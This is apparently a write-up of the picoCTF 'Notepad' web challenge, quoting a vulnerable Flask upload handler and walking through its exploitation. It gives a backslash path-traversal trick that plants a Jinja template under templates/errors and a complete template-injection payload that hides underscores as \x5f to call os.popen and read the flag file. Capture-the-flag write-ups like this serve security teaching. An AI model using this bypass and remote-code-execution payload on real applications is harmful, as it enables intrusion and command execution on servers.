# picoCTF - Notepad writeup

When you open the challenge you see the landing page:
![alt text](../Static/image.png)

The vulnerable handler in `app.py` is:
```python
def create():
    content = request.form.get("content", "")
    if "_" in content or "/" in content:
        return redirect(url_for("index", error="bad_content"))
    if len(content) > 512:
        return redirect(url_for("index", error="long_content", len=len(content)))
    name = f"static/{url_fix(content[:128])}-{token_urlsafe(8)}.html"
    with open(name, "w") as f:
        f.write(content)
    return redirect(name)
```

Key observations:
- `_` and `/` are blacklisted; longer input is redirected to an error template.
- `url_fix` converts backslashes to forward slashes, so a payload with `..\` slips a path traversal past the blacklist.
- The filename uses the first 128 characters of `content` plus an 8-byte token while writing the content verbatim.

Exploit steps:
1) Submit content `..\templates\errors\` + 128 `A`s + `{{ 7*7 }}` to drop a Jinja template under `templates/errors/...` despite the blacklist.
![alt text](../Static/image-2.png)
2) Copy the generated slug from the redirect (e.g., `?error=AAAA...-tZBIgof54dk`) and visit it so Flask renders the crafted error template.
![alt text](../Static/image-3.png)
3) Use a Jinja2 RCE payload that avoids `_` and `/` by encoding `_` as `\x5f` and using only backslashes:
```
..\templates\errors\AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA{{ request|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5fbuiltins\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('echo; cat flag*')|attr('read')() }}
```
4) Loading `/?error=<slug>` executes the payload and prints the flag.
![alt text](../Static/image-4.png)

Notes:
- Backslashes bypass the blacklist and are normalized by `url_fix` into forward slashes.
- Encoding `_` as `\x5f` keeps the payload within allowed characters while still enabling full template SSTI.

